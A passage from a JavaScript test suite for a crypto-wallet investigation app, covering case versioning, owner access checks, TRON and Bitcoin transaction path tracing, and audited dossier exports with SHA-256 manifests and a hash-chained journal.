    addresses: [tron, btc, tron], positions: { [`a:${tron}`]: position, 'a:unknown': {x: 0, y: 0} },
    snapshotId: checkId,
  };
  const saved = await send(app.detail.PUT, { method: 'PUT', body: input });
  assert.equal(saved.status, 200);
  assert.equal((await saved.json()).version, 2);

  const reopened = loadApp(db);
  const response = await send(reopened.detail.GET);
  assert.equal(response.headers.get('Cache-Control'), 'private, no-store');
  const view = await response.json();
  assert.equal(view.document.notes, input.notes);
  assert.equal(view.item.title, input.title);
  assert.deepEqual(view.document.addresses, [{ address: tron, chain: 'tron' }, { address: btc, chain: 'bitcoin' }]);
  assert.equal(view.document.snapshots[0].id, checkId);
  assert.deepEqual(view.document.positions, { [`a:${tron}`]: position });
  const graph = reopened.buildCaseGraph(view.document);
  assert.equal(graph.nodes.length, 3);
  assert.equal(graph.edges[0].transactions[0].txId, 'd'.repeat(64));
  assert.deepEqual(graph.nodes.find(n => n.address === tron), { id: `a:${tron}`, address: tron, type: 'address', risk: 'low', label: graph.nodes[0].label, ...position });
  assert.deepEqual(view.history.map(v => v.version), [2, 1]);
  assert.deepEqual((await (await send(reopened.detail.GET, { version: 1 })).json()).document.addresses, []);
  assert.deepEqual((await (await send(reopened.collection.GET)).json()).cases.map(item => item.id), [id]);

  const unlinked = await send(reopened.detail.PUT, { method: 'PUT', body: { ...input, baseVersion: 2, addresses: [btc], snapshotId: undefined } });
  assert.equal(unlinked.status, 200);
  assert.equal((await unlinked.json()).document.snapshots.length, 0);
  assert.equal((await (await send(reopened.detail.GET, { version: 2 })).json()).document.snapshots.length, 1);
});

test('owner boundaries, invalid address, and concurrent revisions preserve the saved case', async () => {
  const db = mockDatabase();
  const app = loadApp(db);
  assert.equal((await send(app.collection.POST, { method: 'POST', body: { id, title: 'Private case' } })).status, 201);
  const input = { baseVersion: 1, title: 'Revised', notes: 'Private', addresses: [btc], positions: {} };
  assert.equal((await send(app.detail.GET, { owner: null })).status, 401);
  assert.deepEqual((await (await send(app.collection.GET, { owner: 'bob' })).json()).cases, []);
  assert.equal((await send(app.detail.GET, { owner: 'bob', version: 1 })).status, 404);
  assert.equal((await send(app.detail.PUT, { method: 'PUT', owner: 'bob', body: input })).status, 404);
  assert.equal((await send(app.detail.PUT, { method: 'PUT', body: { ...input, addresses: ['bad-wallet'] } })).status, 400);
  assert.equal((await send(app.detail.PUT, { method: 'PUT', body: { ...input, snapshotId: id } })).status, 404);
  assert.equal((await send(app.detail.PUT, { method: 'PUT', body: input })).status, 200);
  assert.equal((await send(app.detail.PUT, { method: 'PUT', body: { ...input, notes: 'Stale edit' } })).status, 409);
  db.race();
  assert.equal((await send(app.detail.PUT, { method: 'PUT', body: { ...input, baseVersion: 2 } })).status, 409);
  assert.equal((await (await send(app.detail.GET)).json()).document.notes, 'Private');
  assert.equal(db.versions.length, 2);
});

test('deep check job records engine phases, preserves concurrent edits and reopens both networks', async () => {
  const db = mockDatabase();
  const historyCalls = [];
  const gate = Promise.withResolvers();
  const app = loadApp(db, { waitForTron: gate.promise, historyCalls });
  await send(app.collection.POST, { method: 'POST', body: { id, title: 'Case' } });
  const edits = { baseVersion: 1, title: 'Case', notes: '', addresses: [tron, btc], positions: {} };
  await send(app.detail.PUT, { method: 'PUT', body: edits });

  const run = (runId, address, owner = 'alice') => send(app.deepCheckJobs.POST, {
    method: 'POST', body: { runs: [{ runId, address }] }, owner,
  });
  assert.equal((await run(id, tron, 'bob')).status, 404);
  assert.equal((await run(id, party)).status, 400);
  assert.deepEqual(db.jobs, []);
  assert.deepEqual(historyCalls, []);

  const response = await run(id, tron);
  assert.equal(response.status, 202);
  assert.match(response.headers.get('cache-control'), /private, no-store/);
  assert.deepEqual((await response.json()).jobs.map(job => [job.id, job.state]), [[id, 'queued']]);
  const [task] = app.afterTasks.splice(0);
  const done = task();
  while (!historyCalls.length) await new Promise(resolve => setImmediate(resolve));
  assert.deepEqual(db.jobStates, [[id, 'collect']]);
  assert.equal((await send(app.detail.PUT, { method: 'PUT', body: { ...edits, baseVersion: 2, notes: 'Another tab added a note' } })).status, 200);
  gate.resolve();
  await done;
  assert.deepEqual(deepCheckJob(db, id), { state: 'saved', version: 4, partial: false, error_code: null });
  const steps = db.jobStates.map(([, state]) => state);
  assert.deepEqual(steps, ['collect', 'analyze', 'save', 'saved']);
  const repeated = await startDeepChecks(app, [{ runId: id, address: tron }]);
  assert.deepEqual((await repeated.json()).jobs.map(job => [job.id, job.state, job.version]), [[id, 'saved', 4]]);
  assert.equal(db.jobStates.length, 4);
  assert.equal((await run(id, btc)).status, 400);
  await startDeepChecks(app, [{ runId: checkId, address: btc }]);
  assert.deepEqual(db.jobStates.filter(([job]) => job === checkId).map(([, state]) => state), steps);
  assert.deepEqual(deepCheckJob(db, checkId), { state: 'saved', version: 5, partial: false, error_code: null });
  assert.deepEqual(historyCalls, [['tron', tron, 800], ['bitcoin', btc, 4]]);

  const reopened = loadApp(db);
  const latest = await (await send(reopened.detail.GET)).json();
  assert.equal(latest.document.notes, 'Another tab added a note');
  assert.deepEqual(latest.document.deepChecks.map(report => [report.id, report.chain, report.evidence[0].txId, report.facts.windowTruncated]), [
    [id, 'tron', 'f'.repeat(64), true], [checkId, 'bitcoin', 'a'.repeat(64), true],
  ]);
  assert.deepEqual((await (await send(reopened.detail.GET, { version: 4 })).json()).document.deepChecks.map(report => report.id), [id]);
  const saved = await send(reopened.detail.PUT, { method: 'PUT', body: { ...edits, baseVersion: 5, notes: 'Later edits' } });
  assert.deepEqual((await saved.json()).document.deepChecks.map(report => report.id), [id, checkId]);
});

test('deep check job saves a provider outage with explicit incomplete history', async () => {
  const db = mockDatabase();
  const app = loadApp(db, { bitcoinOutage: true });
  await send(app.collection.POST, { method: 'POST', body: { id, title: 'Case' } });
  await send(app.detail.PUT, { method: 'PUT', body: { baseVersion: 1, title: 'Case', notes: '', addresses: [btc], positions: {} } });
  assert.equal((await startDeepChecks(app, [{ runId: checkId, address: btc }])).status, 202);
  assert.deepEqual(deepCheckJob(db, checkId), { state: 'saved', version: 3, partial: true, error_code: null });
  const saved = (await (await send(app.detail.GET)).json()).document.deepChecks[0];
  assert.equal(saved.facts.historyStatus, 'error');
  assert.equal(saved.complete, false);
  assert.equal(saved.verdict, 'insufficient');
});

test('TRON traces a chronological path and saves transaction evidence without double-counting snapshots', async () => {
  const end = 'TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t';
  const timestamp = Date.parse(stamp);
  const first = { from: tron, to: party, txId: '1'.repeat(64), amount: 11, timestamp };
  const sameTx = { ...first, amount: 7 };
  const second = { from: party, to: end, txId: '2'.repeat(64), amount: 17, timestamp: timestamp + 1000 };
  const direct = { from: tron, to: end, txId: '3'.repeat(64), amount: 5, timestamp };
  const reversedTime = { from: party, to: end, txId: '4'.repeat(64), amount: 200, timestamp: timestamp - 1000 };
  const historyCalls = [];
  const db = mockDatabase();
  const app = loadApp(db, { tronHistory: { [tron]: [first, sameTx, direct], [end]: [direct, second, reversedTime] }, historyCalls });
  await send(app.collection.POST, { method: 'POST', body: { id, title: 'Trace' } });
  const edits = { baseVersion: 1, title: 'Trace', notes: 'Keep this note', addresses: [tron, end, btc], positions: {} };
  await send(app.detail.PUT, { method: 'PUT', body: edits });
  assert.equal((await startDeepChecks(app, [{ address: tron, runId: id }, { address: end, runId: checkId }])).status, 202);
  assert.deepEqual([deepCheckJob(db, id), deepCheckJob(db, checkId)].map(job => [job.state, job.version]), [['saved', 3], ['saved', 4]]);
  const view = await (await send(app.detail.GET)).json();
  const graph = app.buildCaseGraph(view.document);
  const directEdge = graph.edges.find(edge => edge.source === `a:${tron}` && edge.target === `a:${end}`);
  assert.equal(directEdge.volume, 5);
  assert.deepEqual(directEdge.transactions.map(tx => tx.txId), [direct.txId]);
  const [oneHop, twoHops] = app.findCasePaths(view.document, tron, end);
  assert.deepEqual(oneHop.hops.map(item => item.txId), [direct.txId]);
  assert.deepEqual(twoHops.hops.map(item => [item.txId, item.amount, item.reportId]), [[first.txId, 18, id], [second.txId, 17, checkId]]);
  assert.deepEqual(app.findCasePaths(view.document, end, tron), []);
  assert.deepEqual(app.findCasePaths(view.document, tron, btc), []);
  const candidate = app.answerCaseQuestion(view.document, { kind: 'path', from: tron, to: end });
  assert.equal(candidate.saved, false);
  assert.deepEqual(candidate.rows[1].citations, ['E1', 'E2']);
  const key = app.casePathKey(twoHops);
  const input = { from: tron, to: end, key, baseVersion: view.version };
  assert.equal((await send(app.paths.POST, { method: 'POST', owner: 'bob', body: input })).status, 404);
  assert.equal((await send(app.paths.POST, { method: 'POST', body: { ...input, key: 'invented' } })).status, 404);
  assert.equal((await send(app.paths.POST, { method: 'POST', body: { ...input, baseVersion: 1 } })).status, 409);
  const response = await send(app.paths.POST, { method: 'POST', body: input });
  assert.equal(response.status, 200);
  assert.equal((await response.json()).version, 5);
  assert.equal((await (await send(app.paths.POST, { method: 'POST', body: input })).json()).version, 5);
  assert.equal(historyCalls.length, 2);
  const reopened = loadApp(db);
  const saved = await (await send(reopened.detail.GET)).json();
  assert.deepEqual(saved.document.paths[0].hops, twoHops.hops);
  const answer = reopened.answerCaseQuestion(saved.document, { kind: 'path', from: tron, to: end });
  assert.equal(answer.saved, true);
  assert.deepEqual(answer.rows[0].citations, ['E3']);
  assert.equal(saved.document.notes, edits.notes);
  const versionBefore = await (await send(reopened.detail.GET, { version: 4 })).json();
  assert.equal(versionBefore.document.paths, undefined);
  const edited = await send(reopened.detail.PUT, {
    method: 'PUT', body: { ...edits, baseVersion: 5, notes: 'Updated', positions: { [`a:${party}`]: { x: 50, y: 60 } } },
  });
  const laterDocument = (await edited.json()).document;
  assert.deepEqual(laterDocument.paths[0].hops, twoHops.hops);
  assert.deepEqual(laterDocument.positions[`a:${party}`], { x: 50, y: 60 });

  const criteria = { asset: 'USDT', from: '2026-11-29', through: '2026-11-29', minimum: '17,000000' };
  const [filtered] = reopened.findCasePaths(laterDocument, tron, end, criteria);
  assert.deepEqual(filtered.hops, twoHops.hops);
  assert.deepEqual(filtered.criteria, { asset: 'USDT', from: criteria.from, through: criteria.through, minimumUnits: '17000000' });
  assert.deepEqual(reopened.findCasePaths(laterDocument, tron, end, { ...criteria, minimum: '17.000001' }), []);
  assert.deepEqual(reopened.findCasePaths(laterDocument, tron, end, { ...criteria, from: '2026-11-28', through: '2026-11-28' }), []);
  const filteredInput = { ...input, baseVersion: 6, key: reopened.casePathKey(filtered), criteria };
  const saveFiltered = body => send(reopened.paths.POST, { method: 'POST', body });
  assert.equal((await saveFiltered({ ...filteredInput, criteria: { ...criteria, asset: 'BTC' } })).status, 400);
  assert.equal((await saveFiltered({ ...filteredInput, criteria: { ...criteria, minimum: '16' } })).status, 404);
  const filteredResponse = await saveFiltered(filteredInput);
  assert.equal(filteredResponse.status, 200);
  const filteredView = await filteredResponse.json();
  assert.equal(filteredView.version, 7);
  assert.deepEqual(filteredView.document.paths[1].criteria, filtered.criteria);
  assert.equal((await (await saveFiltered({ ...filteredInput, criteria: { ...criteria, minimum: '17' } })).json()).version, 7);
  assert.equal(historyCalls.length, 2);
});

test('BTC path survives reopening and excludes change, ambiguous inputs and unorderable hops', async () => {
  const end = '3J98t1WpEZ73CNmQviecrnyiWrnqRhWNLy';
  const middle = 'btc-mid';
  const timestamp = Date.parse(stamp) / 1000;
  const tx = (id, blockTime, from, outputs) => ({
    txid: id.repeat(64), status: { confirmed: true, block_time: blockTime },
    vin: from.map(scriptpubkey_address => ({ prevout: { scriptpubkey_address, value: 100000 } })),
    vout: outputs.map(([scriptpubkey_address, value]) => ({ scriptpubkey_address, value })),
  });
  const first = tx('a', timestamp, [btc], [[btc, 40_000], [middle, 20_000], [middle, 30_000]]);
  const ambiguous = tx('b', timestamp + 1, [btc, 'other'], [[end, 50_000]]);
  const sameTime = tx('c', timestamp, [middle], [[end, 10_000]]);
  const second = tx('d', timestamp + 3, [middle], [[end, 30_000]]);
  const db = mockDatabase();
  const heavy = tx('e', timestamp, [btc], Array.from({ length: 9 }, (_, i) => [`heavy-${i}`, 60_000]));
  const history = { [btc]: [first, ambiguous, heavy], [end]: [second, sameTime, ambiguous] };
  const app = loadApp(db, { bitcoinHistory: history });
  await send(app.collection.POST, { method: 'POST', body: { id, title: 'BTC trace' } });
  await send(app.detail.PUT, { method: 'PUT', body: { baseVersion: 1, title: 'BTC trace', notes: '', addresses: [btc, end], positions: {} } });
  assert.equal((await startDeepChecks(app, [{ address: btc, runId: id }, { address: end, runId: checkId }])).status, 202);
  assert.deepEqual([deepCheckJob(db, id), deepCheckJob(db, checkId)].map(job => [job.state, job.version]), [['saved', 3], ['saved', 4]]);
  const view = await (await send(app.detail.GET)).json();
  assert.ok(!app.buildCaseGraph(view.document).edges.some(edge => edge.source === `a:${btc}` && edge.target === `a:${middle}`));
  const oracle = structuredClone(view.document);
  oracle.deepChecks[1].evidence = oracle.deepChecks[1].evidence.filter(tx => tx.txId !== second.txid);
  assert.deepEqual(app.findCasePaths(oracle, btc, end), []);
  const criteria = { asset: 'BTC', from: '2026-11-29', through: '2026-11-29', minimum: '0.00030000' };
  assert.deepEqual(app.findCasePaths(view.document, btc, end, { ...criteria, minimum: '0.00030001' }), []);
  const candidates = app.findCasePaths(view.document, btc, end, criteria);
  assert.equal(candidates.length, 1);
  const [candidate] = candidates;
  assert.deepEqual(candidate.hops.map(item => [item.txId, item.amount]), [[first.txid, 0.0005], [second.txid, 0.0003]]);
  const result = await send(app.paths.POST, { method: 'POST', body: {
    from: btc, to: end, key: app.casePathKey(candidate), baseVersion: view.version, criteria,
  } });
  assert.equal(result.status, 200);
  const reopened = loadApp(db);
  const saved = (await (await send(reopened.detail.GET)).json()).document;
  assert.deepEqual(saved.paths[0].hops, candidate.hops);
  assert.equal(saved.paths[0].criteria.minimumUnits, '30000');
  assert.ok(reopened.buildCaseGraph(saved).edges.some(edge => edge.source === `a:${btc}` && edge.target === `a:${middle}` && edge.asset === 'BTC' && edge.volume === 0.0005));
});

test('a period can select an older direct transfer without counting a repeated TRON event twice', () => {
  const app = loadApp(mockDatabase());
  const hit = {
    asset: 'USDT', txId: 'a'.repeat(64), amount: 9.000001, amountUnits: '9000001', eventIndex: 1,
    timestamp: Date.parse('2026-11-29T23:59:59.999Z'), from: [tron], to: [party], attribution: 'direct',
  };
  const secondEvent = { ...hit, amount: 1, amountUnits: '1000000', eventIndex: 2 };
  const latest = { ...hit, txId: 'b'.repeat(64), timestamp: Date.parse('2026-11-30T00:00:00Z') };
  const report = { id, chain: 'tron', address: tron, facts: {}, generatedAt: '2026-11-30T01:00:00Z',
    evidence: [hit, hit, secondEvent, latest] };
  const document = {
    addresses: [{ chain: 'tron', address: tron }, { chain: 'tron', address: party }],
    deepChecks: [report, { ...report, id: checkId, generatedAt: '2026-11-30T02:00:00Z',
      evidence: [hit, secondEvent].map(tx => ({ ...tx, timestamp: undefined })) }],
  };
  assert.equal(app.findCasePaths(document, tron, party)[0].hops[0].txId, latest.txId);
  const criteria = { asset: 'USDT', from: '2026-11-29', through: '2026-11-29', minimum: '10.000001' };
  const [path] = app.findCasePaths(document, tron, party, criteria);
  assert.deepEqual(path.hops.map(hop => [hop.txId, hop.amountUnits, hop.reportId]), [[hit.txId, '10000001', id]]);
  assert.deepEqual(app.findCasePaths(document, tron, party, { ...criteria, minimum: '10.000002' }), []);
});

function pdfText(node) {
  if (node == null || typeof node === 'boolean') return '';
  if (typeof node === 'string' || typeof node === 'number') return String(node);
  if (Array.isArray(node)) return node.map(pdfText).join(' ');
  if (typeof node.type === 'function') return pdfText(node.type(node.props));
  return pdfText(node.props?.children);
}

for (const [chain, address] of [['tron', tron], ['bitcoin', btc]]) {
  test('stopped and continued dossier uses the pinned ' + chain + ' case version and owner', async () => {
    const db = mockDatabase();
    const app = loadApp(db, { renderer: await import('@react-pdf/renderer') });
    await send(app.collection.POST, { method: 'POST', body: { id, title: 'Export' } });
    const base = (await (await send(app.detail.GET)).json()).document;
    const resumeId = '09c5a541-e0ed-4b0c-806a-edbd63ddc893';
    const txId = 'e'.repeat(64);
    const tronRun = chain === 'tron';
    const asset = tronRun ? 'USDT' : 'BTC';
    const units = tronRun ? '9007199254740993' : '1';
    const rows = tronRun ? [0, 1].map(eventIndex => ({
      txId, direction: 'incoming', amountUnits: units, from: party, to: address, eventIndex,
    })) : [{ txId, direction: 'incoming', amountUnits: units }];
    db.jobs.push({ id: checkId, owner_id: 'alice', case_id: id, version: 2, state: 'stopped',
      address, chain, history_cutoff: stamp, resume_of: null, checkpoint_rows: rows });
    const stoppedChecks = [{ id: checkId, address, chain, stoppedAt: stamp, count: rows.length }];
    async function save(version, document) {
      await db.storageClient().rpc('commit_wallet_case', { p_owner: 'alice', p_case: id, p_base: version, p_document: document });
    }
    await save(1, { ...base, stoppedChecks });
    const evidence = [...rows, { ...rows[0], txId: 'd'.repeat(64) }].map(row => ({
      ...row, asset, from: [party], to: [address], amount: Number(units) / (tronRun ? 1e6 : 1e8),
    }));
    await save(2, { ...base, stoppedChecks, deepChecks: [{ id: resumeId, address, chain, generatedAt: '2026-11-30T00:00:00Z',
      complete: true, score: 0, verdict: 'clean', flags: [], evidence, counterparties: [],
      continuedCollection: { stoppedRunId: checkId, historyCutoff: stamp } }] });
    const request = (v, format = 'json', owner = 'alice') => app.dossier.GET(
      new Request('https://wallet.example/api/cases/' + id + '/dossier?version=' + v + '&format=' + format,
        { headers: { authorization: owner } }), { params: Promise.resolve({ id }) });
    assert.equal((await (await request(1)).json()).collections, undefined);
    const original = (await (await request(2)).json()).collections;
    assert.deepEqual(original[0].rows, rows);
    assert.equal(original[0].score, null);
    assert.equal(original.length, 1);
    const current = (await (await request(3)).json()).collections;
    assert.deepEqual(current[0], original[0]);
    assert.equal(current[1].parentId, checkId);
    assert.equal(current[1].recordCount, rows.length + 1);
    assert.equal(current[1].amountBasis, tronRun ? 'token_transfer' : 'net_address_change');
    const csv = app.csvCells(await (await request(3, 'csv')).text());
    const records = csv.filter(row => row[2] === 'collection_record' && row[5] === resumeId);
    assert.equal(records.length, rows.length + 1);
    assert.equal(records[0][10], tronRun ? '9007199254.740993' : '0.00000001');
    assert.equal(records.at(-1)[9], 'd'.repeat(64));
    if (tronRun) assert.deepEqual(records.slice(0, 2).map(row => JSON.parse(row[13]).eventIndex), [0, 1]);
    assert.equal((await request(3, 'json', 'bob')).status, 404);
    for (const changes of [{ owner_id: 'bob' }, { case_id: resumeId }, { version: 3 }, { checkpoint_rows: [] }]) {
      const originalJob = db.jobs[0];
      db.jobs[0] = { ...originalJob, ...changes };
      assert.equal((await request(2)).status, 503);
      db.jobs[0] = originalJob;
    }
    db.jobs[0].checkpoint_rows = [];
    await save(3, { ...base, stoppedChecks: [{ ...stoppedChecks[0], count: 0 }] });
    assert.deepEqual((await (await request(4)).json()).collections[0].rows, []);
  });
}

test('print and CSV preserve the event, exact units and analyst decision for the requested version', async () => {
  const db = mockDatabase(), documents = [];
  const app = loadApp(db, { renderer: await import('@react-pdf/renderer'), onDossierDocument: doc => documents.push(doc) });
  await send(app.collection.POST, { method:'POST', body:{id,title:'Event dossier'} });
  const base = (await (await send(app.detail.GET)).json()).document;
  const txId = 'a'.repeat(64);
  const observations = ['9007199254740993','6000000'].map(amountUnits => ({source:'snapshot', from:tron, to:party, amountUnits, checkedAt:stamp}));
  const graph = {nodes:[],edges:[],width:500,height:400,tronTransferConflicts:[{txId,eventIndex:0,observations}]};
  const snapshot = { id:checkId,chain:'tron',address:tron,checkedAt:stamp,graph };
  const decision = { txId,eventIndex:0,mode:'follow_up',note:'Compare the two records.',version:3,savedAt:stamp };
  const commit = (v,doc) => db.storageClient().rpc('commit_wallet_case',{p_owner:'alice',p_case:id,p_base:v,p_document:doc});
  const evidence = {...base,snapshots:[snapshot]};
  await commit(1,evidence);
  await commit(2,{...evidence,transferDecisions:[decision]});
  await commit(3,{...evidence,transferDecisions:[{...decision,mode:'verify',note:'Exact log matched.',version:4,
    match:{observation:observations[0],block:12345,blockTime:Date.parse(stamp)}}]});
  const get = (v,format) => app.dossier.GET(new Request('https://wallet.example/dossier?version='+v+'&format='+format+'&lang=en',
    {headers:{authorization:'alice'}}),{params:Promise.resolve({id})});
  for(const [v,label] of [[2,'Awaiting analyst review'],[3,'Follow-up needed'],[4,'Receipt matched']]) {
    assert.equal((await get(v,'pdf')).status,200);
    const text=pdfText(documents.at(-1));
    assert.ok(text.includes(label));
    assert.match(text,/9,007,199,254\.740993/);
    const rows=app.csvCells(await (await get(v,'csv')).text());
    const variants=rows.filter(row=>row[2]==='disputed_observation');
    assert.deepEqual(variants.map(row=>row[10]).sort(),['6','9007199254.740993']);
    const decisions=rows.filter(row=>row[2]==='transfer_decision');
    if(v===2) { assert.equal(decisions.length,0);continue; }
    const fields=JSON.parse(decisions[0][13]);
    assert.equal(fields.eventIndex,0);
    assert.equal(fields.decisionVersion,v);
    assert.ok(text.includes(fields.note));
    assert.equal(fields.status,v===3?'follow_up':'matched');
    assert.equal(decisions[0][10],v===3?'':'9007199254.740993');
  }
});

test('case ZIP of schema 4 is built anew from the exact version text and the rows of its case; the export row comes after it with its sums (review F2, F5)', async () => {
  const db = mockDatabase();
  const app = loadApp(db, { renderer: await import('@react-pdf/renderer') });
  const { createHash } = require('node:crypto');
  const { unzipSync } = require('fflate');
  const sha = bytes => createHash('sha256').update(bytes).digest('hex');
  const other = 'c4bd34cd-cd40-4507-973c-4f21adaf888c';
  const download = (v = 1, lang = 'en', owner = 'alice', method = 'POST', format = 'zip') => app.dossier[method](
    new Request('https://wallet.example/api/cases/' + id + '/dossier?version=' + v + '&format=' + format + '&lang=' + lang,
      { method, headers: { authorization: owner } }), { params: Promise.resolve({ id }) });
  const exported = () => JSON.parse(db.journal.at(-1).detail);
  await send(app.collection.POST, { method: 'POST', body: { id, title: 'Original' } });
  // A row of another case: no package of this case carries it (review F2).
  await send(app.collection.POST, { method: 'POST', body: { id: other, title: 'Another case' } });
  assert.equal((await download(1, 'en', 'alice', 'GET')).status, 405);
  assert.equal((await download(1, 'en', 'bob')).status, 404);
  assert.deepEqual(db.journal.map(row => row.action), ['case.version', 'case.version'], 'a refused export writes no row');
  const [first, racing] = await Promise.all([download(), download()]);
  assert.deepEqual([first.status, racing.status], [200, 200]);
  assert.equal(db.packages.length, 0, 'a package is no longer stored');
  const bytes = Buffer.from(await first.arrayBuffer());
  assert.equal(first.headers.get('x-archive-sha256'), sha(bytes));
  const files = unzipSync(bytes);
  const manifest = JSON.parse(Buffer.from(files['manifest.json']));
  assert.deepEqual([manifest.schema, manifest.version, manifest.caseId], [4, 1, id]);
  assert.equal(first.headers.get('x-manifest-sha256'), sha(files['manifest.json']));
  assert.deepEqual(manifest.files.map(entry => entry.name).sort(),
    ['audit.json', 'dossier.csv', 'dossier.json', 'dossier.pdf', 'history.json', 'metrics.json', 'version.json']);
  for (const { name, size, sha256: sum } of manifest.files) {
    assert.equal(files[name].length, size);
    assert.equal(sha(files[name]), sum);
  }
  // version.json is the exact text whose sum the database keeps; its saving row is in the package.
  const stored = db.versions.find(row => row.case_id === id && row.version === 1);
  assert.equal(Buffer.from(files['version.json']).toString(), jsonbText(stored.document));
  assert.equal(manifest.versionSha256, stored.sha256);
  const journal = JSON.parse(Buffer.from(files['audit.json']));
  assert.deepEqual([journal.caseId, journal.version, journal.lang, journal.ownerId], [id, 1, 'en', 'alice']);
  assert.ok(journal.rows.every(row => row.object_kind === 'case' && row.object_id === id), 'rows of this case only');
  assert.deepEqual(JSON.parse(journal.rows[0].detail), { version: 1, sha256: stored.sha256 });
  const head = journal.rows.at(-1);
  assert.deepEqual(manifest.auditHead, { seq: head.seq, hash: head.hash });
  assert.deepEqual(journal.rows.map(row => row.seq), journal.rows.map(row => row.seq).sort((a, b) => a - b));
  assert.ok(journal.rows.every(row => row.hash === auditHash(row, 'alice') && row.detail_sha256 === sha(row.detail)));
  // Each export row comes after its build and holds the manifest and archive sums of what went out (review F5).
  assert.deepEqual(db.journal.map(row => row.action), ['case.version', 'case.version', 'case.export', 'case.export']);
  const sums = db.journal.slice(2).map(row => JSON.parse(row.detail));
  assert.ok(sums.some(detail => detail.manifestSha256 === first.headers.get('x-manifest-sha256') && detail.archiveSha256 === sha(bytes)));
  for (const detail of sums) assert.deepEqual(Object.keys(detail).sort(), ['archiveSha256', 'format', 'lang', 'manifestSha256', 'sha256', 'version']);
  // The head of a package is the newest row of its case when it is built; the export row follows it.
  const next = await download();
  const nextBytes = Buffer.from(await next.arrayBuffer());
  const nextRows = JSON.parse(Buffer.from(unzipSync(nextBytes)['audit.json'])).rows;
  assert.equal(nextRows.at(-1).seq, db.journal.at(-2).seq);
  assert.deepEqual(exported(), { version: 1, format: 'zip', lang: 'en', sha256: stored.sha256,
    manifestSha256: next.headers.get('x-manifest-sha256'), archiveSha256: sha(nextBytes) });
  // Every other format: one row after the build, with the SHA-256 of the file given out.
  for (const format of ['json', 'csv', 'pdf', 'xlsx']) {
    const response = await download(1, 'en', 'alice', 'GET', format);
    assert.equal(response.status, 200, format);
    const body = Buffer.from(await response.arrayBuffer());
    assert.deepEqual(exported(), { version: 1, format, lang: 'en', sha256: stored.sha256, fileSha256: sha(body) }, format);
  }
  // A later version does not change what the package of version 1 proves.
  assert.equal((await send(app.detail.PUT, { method: 'PUT', body: { baseVersion: 1, title: 'Later', notes: '', addresses: [tron], positions: {} } })).status, 200);
  const later = unzipSync(Buffer.from(await (await download()).arrayBuffer()));
  assert.deepEqual(later['version.json'], files['version.json']);
  assert.equal(JSON.parse(Buffer.from(later['manifest.json'])).versionSha256, manifest.versionSha256);
  assert.equal((await download(2)).status, 200);
  assert.equal((await download(1, 'ru')).status, 200);
  // A version whose text no longer gives its sum is not given out in any format, and the mismatch is a journal row.
  const original = structuredClone(stored.document);
  stored.document.title = 'Changed under the sum';
  for (const [method, format] of [['POST', 'zip'], ['GET', 'json'], ['GET', 'pdf']]) {
    const refused = await download(1, 'en', 'alice', method, format);
    assert.equal(refused.status, 409, format);
    assert.deepEqual(await refused.json(), { error: 'evidence_mismatch' });
    assert.equal(db.journal.at(-1).action, 'evidence.mismatch');
    assert.deepEqual(Object.keys(exported()).sort(), ['computed', 'format', 'lang', 'sha256', 'version']);
  }
  stored.document = original;
  assert.equal((await download()).status, 200);
  // A journal row that no longer gives its hash stops the package before a byte goes out, and a failed build writes no row.
  db.journal[0].detail = db.journal[0].detail.replace('"version": 1', '"version": 9');
  const rows = db.journal.length;
  const broken = await download();
  assert.equal(broken.status, 409);
  assert.deepEqual(await broken.json(), { error: 'audit_mismatch' });
  assert.equal(db.journal.length, rows);
});

test('a full case storage budget still serves the dossier ZIP without storing it', async () => {
  const db = mockDatabase();
  const app = loadApp(db, { renderer: await import('@react-pdf/renderer') });
  const { createHash } = require('node:crypto');
  const { unzipSync } = require('fflate');
  await send(app.collection.POST, { method: 'POST', body: { id, title: 'Full budget' } });
  db.fillStorage();
  const response = await app.dossier.POST(new Request('https://wallet.example/api/cases/' + id + '/dossier?version=1&format=zip&lang=en',
    { method: 'POST', headers: { authorization: 'alice' } }), { params: Promise.resolve({ id }) });
  assert.equal(response.status, 200);
  assert.equal(response.headers.get('content-type'), 'application/zip');
  const bytes = Buffer.from(await response.arrayBuffer());
  assert.equal(response.headers.get('x-archive-sha256'), createHash('sha256').update(bytes).digest('hex'));
  assert.equal(JSON.parse(Buffer.from(unzipSync(bytes)['manifest.json'])).caseId, id);
  assert.equal(db.packages.length, 0);
});

/** assets/verify-case.html as the owner opens it, in English: the lines it writes for a ZIP and the manifest sum. */
function offlineVerifier() {
  const vm = require('node:vm');
  const { webcrypto } = require('node:crypto');
  const html = fs.readFileSync(path.join(__dirname, '../assets/verify-case.html'), 'utf8');
  const context = vm.createContext({
    matchTronReceipt: require('../src/lib/tron/receipt-proof.cjs').matchTronReceipt, fflate: require('fflate'), Blob, Uint8Array,
    crypto: webcrypto, URLSearchParams, location: { search: '?lang=en' }, navigator: { language: 'en' },
    document: { documentElement: {}, getElementById: () => ({ textContent: '' }) },
  });
  const offline = vm.runInContext(html.match(/<script>([\s\S]*?)<\/script>/)[1] + '\n({verify,unpack})', context);
  return async (bytes, hash) => {
    const lines = [];
    await offline.verify(offline.unpack(new Uint8Array(bytes)), hash, line => lines.push(line));
    return lines;
  };
}

test('the package of an old version carries the row that saved it, even behind 500 newer rows of the case', async () => {
  const { createHash } = require('node:crypto');
  const { unzipSync } = require('fflate');
  const owner = '0f8fad5b-d9cb-469f-a165-70867728950e';
  const db = mockDatabase();
  const app = loadApp(db, { renderer: await import('@react-pdf/renderer') });
  assert.equal((await send(app.collection.POST, { method: 'POST', owner, body: { id, title: 'Saved often' } })).status, 201);
  for (let base = 1; base <= 501; base++) {
    await db.storageClient().rpc('commit_wallet_case', { p_owner: owner, p_case: id, p_base: base, p_document: { title: 'Saved often',
      notes: 'Save ' + base, addresses: [], snapshots: [], positions: {} } });
  }
  assert.equal(db.journal.length, 502);
  const response = await app.dossier.POST(new Request('https://wallet.example/api/cases/' + id + '/dossier?version=2&format=zip&lang=en',
    { method: 'POST', headers: { authorization: owner } }), { params: Promise.resolve({ id }) });
  assert.equal(response.status, 200);
  const bytes = Buffer.from(await response.arrayBuffer());
  const rows = JSON.parse(Buffer.from(unzipSync(bytes)['audit.json'])).rows;
  assert.deepEqual([rows.length, rows[0].seq, rows.at(-1).seq], [501, 2, 502]);
  assert.deepEqual(JSON.parse(rows[0].detail), { version: 2, sha256: db.versions.find(row => row.version === 2).sha256 });
  const lines = await offlineVerifier()(bytes, response.headers.get('x-manifest-sha256'));
  assert.ok(lines.includes('The version text matches its sum in journal row 2 · tied to the head'), lines.join('\n'));
